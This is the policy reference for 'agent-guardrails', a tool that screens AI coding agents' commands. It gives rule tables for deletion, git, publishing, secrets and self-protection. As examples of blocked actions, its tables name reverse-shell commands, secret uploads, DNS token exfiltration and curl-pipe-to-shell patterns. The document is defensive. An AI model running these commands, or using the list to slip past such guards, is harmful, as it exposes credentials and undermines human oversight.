# Policy reference

Every finding has a **rule** name and a **category**. In your user config, `[decisions]` takes either:

```toml
[decisions]
force-push = "ask"      # one rule
unverifiable = "deny"   # every rule in a category
```

- A rule setting wins over a category setting.
- A repository's `.agent-guardrails.toml` may only set `deny`.

The categories are:
- the three promises: `destroy`, `expose` and `leak`;
- `self`, for the guard and its hooks;
- `protect`, for settings and files that change how the machine behaves;
- `unverifiable`, for what the guard can't see through.

## Protected places

Paths are judged by where they land. The groups are checked in this order:

| group | default | what is in it |
|---|---|---|
| `self` | deny | the project's and your `.claude/hooks`, `~/.claude/plugins`, the guard's config and installed files, `.git/hooks`, `.git/config`, Codex and Cursor `hooks.json` |
| `credentials` | deny | `~/.ssh`, `~/.aws`, gcloud, Azure, kube, Docker and GnuPG config, `.netrc`, `.git-credentials`, `.npmrc`, `.pypirc`, gh config, Claude and Codex credentials |
| `system` | deny | `/etc`, `/usr`, `/bin`, `/boot`, `/opt`, `/var/lib`, `/System`, `/Library`, `C:\Windows`, `C:\Program Files` |
| `agent-settings` | ask | Claude Code, Gemini CLI and Codex settings, `.mcp.json`, `.vscode/settings.json` |
| `startup` | ask | shell rc files, `.gitconfig`, PowerShell profiles, LaunchAgents, autostart and Startup folders |
| `review` | ask | `.github/workflows`, CODEOWNERS, CI files, husky and pre-commit config |

**Secret files** are a separate list: `.env` and `.env.*`, keys and certificates, keystores, credentials JSON, Terraform state, `/proc/*/environ` and the credential files above. Templates are not secret: `.env.example`, `.env.sample`, `*.pub`, `~/.ssh/config`, `known_hosts`. In your config, `[paths] secret` adds patterns and `not_secret` removes them; any group name adds paths to that group.

## Deleting

A delete with a wildcard is also checked against the protected names it can match: `rm -rf .g?t` is judged as deleting `.git`.

| rule | default | when |
|---|---|---|
| `delete-root` | deny | the whole drive |
| `delete-home` | deny | your home folder or a folder above it, or above the project |
| `delete-project` | deny | the project root itself |
| `delete-git` | deny / ask | the repository's `.git` (ask when only some of its files) |
| `delete-outside` | deny | everything in a folder outside the project (temp folders are fine) |
| `delete-outside-file` | ask | a single file outside the project |
| `delete-self`, `delete-credentials`, `delete-system` | deny | anything in those groups |
| `delete-agent-settings`, `delete-startup`, `delete-review` | ask | anything in those groups |
| `delete-protected-tree` | ask | a broad `find -delete` or filtered delete over a folder that holds protected files |
| `delete-unknown` | ask | a path only known at run time |
| `disk-format`, `disk-overwrite` | deny | `mkfs`, `wipefs`, `diskpart`, `Format-Volume`, `dd`/redirects onto a disk device |
| `delete-backups` | deny | shadow copies and backup catalogs (`vssadmin`, `wbadmin`) |
| `registry-system-delete` | deny | deleting machine-wide registry keys, Run keys included |
| `permissions-tree` | deny | recursive `chmod`/`chown` over the system, your home or the project root |
| `permissions-outside` | ask | recursive permission changes outside the project |

## Git and other recoverable-but-painful work

| rule | default | when |
|---|---|---|
| `force-push` | deny / ask | `push --force` or `+ref` (ask with `--force-with-lease`) |
| `push-mirror` | deny | `push --mirror` |
| `delete-remote-branch` | ask | `push --delete`, `push origin :branch` |
| `git-reset-hard`, `git-clean`, `git-discard` | ask | `reset --hard`, `clean -f`, `checkout -- .`, `restore .` |
| `git-branch-force-delete`, `git-stash-drop` | ask | `branch -D`, `stash drop/clear` |
| `git-history-rewrite`, `git-reflog-expire`, `git-gc-prune`, `git-update-ref-delete` | ask | `filter-branch`/`filter-repo`, reflog expiry, `gc --prune=now`, `update-ref -d` |
| `db-drop` | ask | `DROP`, `TRUNCATE`, `DELETE` without `WHERE`, `FLUSHALL`, `dropdb`, migration resets |
| `cloud-delete`, `cloud-apply` | ask | AWS, GCP and Azure deletes, `kubectl delete`, `terraform destroy`/`apply -auto-approve`, Pulumi, CDK |
| `delete-repo`, `delete-release`, `delete-secret`, `delete-key`, `api-delete`, `unpublish` | ask | destructive `gh` and registry operations |
| `docker-prune` | ask | `docker system/volume prune`, `volume rm` |
| `shutdown`, `kill-all`, `kill-many`, `kill-system` | ask | shutdown and reboot, killing every process, or a process the desktop needs |
| `crontab-remove`, `wipe-free-space`, `empty-recycle-bin`, `registry-delete` | ask | |

## Going public

| rule | default | when |
|---|---|---|
| `make-public` | ask | `gh repo create` without `--private`, visibility changes, public gists, API calls that set `private: false`, public S3 ACLs, `allUsers` grants, public Azure storage |
| `publish` | ask | npm, pnpm, yarn, bun, PyPI (twine, poetry, uv), cargo, gem, NuGet, Maven, Gradle, VS Code extensions, Helm, goreleaser, `docker push` |
| `publish-release` | ask | `gh release create/upload/edit` |
| `deploy` | ask | Vercel, Netlify, Wrangler, Firebase, Fly and similar production deploys |
| `tunnel` | ask | ngrok, cloudflared, Tailscale Funnel, VS Code tunnels, `ssh -R`/`-D` |
| `open-port` | ask | listening `nc`/`socat`, inbound firewall rules |
| `reverse-shell` | ask | `nc -e`, `socat exec:`, a shell wired to `/dev/tcp` |
| `raw-socket` | ask | any other redirect to `/dev/tcp` or `/dev/udp` |
| `cloud-permissions` | ask | other changes to who can read S3 or Cloud Storage data |

## Secrets

| rule | default | when |
|---|---|---|
| `read-secret` | deny | showing a secret file to the agent (`cat`, `head`, `grep`, `base64`, `Format-Hex`, `git show HEAD:.env`, `copy .env con`, the Read tool...) |
| `print-secret` | deny | printing a secret variable (`echo $GITHUB_TOKEN`, `$env:OPENAI_API_KEY`) |
| `send-secret` | deny | sending a secret variable, a dump of the whole environment, or a token written into the command to a host that isn't allowed, including inside a name looked up in DNS (`nslookup "$TOKEN.example.com"`) |
| `send-secret-file` | deny | uploading a secret file (`curl -d @.env`, `scp ~/.ssh/id_rsa ...`) |
| `copy-secret`, `archive-secret` | ask | copying a secret file, or packing a folder that holds secrets |
| `env-dump` | ask | printing every environment variable (`env`, `printenv`, `Get-ChildItem env:`) |
| `print-token`, `read-secret-store` | ask | `gh auth token`, a registry password on the command line (`docker login -p`), cloud secret stores, Kubernetes secrets |
| `link-to-protected` | ask | a link pointing at a protected file (writes through it are judged as writes to the target) |

Allowed hosts for secret variables by default: localhost, GitHub, GitLab, npm, PyPI, and the Anthropic, OpenAI and Google AI APIs. Add your own with `[network] allow_hosts`.

## The guard itself

| rule | default | when |
|---|---|---|
| `write-self`, `delete-self` | deny | the guard's files and config, the agent's hooks, git hooks |
| `skip-git-hooks` | deny | `--no-verify`, `commit -n`, `HUSKY=0`, `SKIP=`, `LEFTHOOK=0`, whether set on the command, exported, or set earlier in the same command (`$env:HUSKY = '0'`, `set HUSKY=0`) |
| `git-hooks-path` | deny | changing `core.hooksPath` |
| `uninstall-self` | deny | `pip`, `pipx`, `uv`, `brew` or `conda` uninstalling agent-guardrails |
| `write-agent-settings` | ask | editing the agent's settings, where the hook is registered |

## Settings that change how the machine behaves

| rule | default | when |
|---|---|---|
| `write-startup`, `write-review` | ask | shell rc files, profiles, autostart, CI workflows, CODEOWNERS |
| `persistence`, `registry-autostart` | ask | services, launch agents, scheduled tasks, Run keys |
| `persistent-env` | ask | `setx`, user or machine environment variables |
| `git-global-config` | ask | `git config --global/--system` |
| `disable-protection` | deny | turning off or excluding paths from Microsoft Defender |
| `execution-policy`, `elevate`, `accounts`, `boot-config`, `clear-logs` | ask | `Set-ExecutionPolicy`, `-Verb RunAs`, user accounts, `bcdedit`, clearing event logs |
| `store-token`, `docker-host-access`, `cloud-iam` | ask | saving a registry token in npm config, privileged containers or host mounts, AWS, GCP and Azure access changes |

## What the guard can't see through

All of these are **ask**: a person looks before it runs.

| rule | when |
|---|---|
| `dynamic-command` | the program name comes from a variable or a substitution |
| `dynamic-code`, `dynamic-path`, `dynamic-script` | code or paths built at run time (`eval "$x"`, `shutil.rmtree('.cl' + 'aude')`) |
| `remote-code` | code downloaded and run in one go (`curl ... \| bash`, `iwr ... \| iex`) |
| `decoded-code` | decoded text piped into a shell (`base64 -d \| sh`) |
| `piped-code` | any other program's output piped into a shell |
| `write-then-run` | a script written and run in the same command |
| `encoded-command` | `powershell -EncodedCommand` (also decoded and judged) |
| `write-unknown`, `extract-unknown`, `patch-unknown` | a write, unpack or patch whose target is only known at run time |
| `git-worktree`, `git-shell-alias`, `git-config-exec` | git pointed at another folder, or set up to run programs |
| `sed-exec`, `tar-command`, `compile-code`, `load-assembly`, `memory-tricks` | tools that run code given to them |
| `nesting`, `unparseable` | too deep to follow |
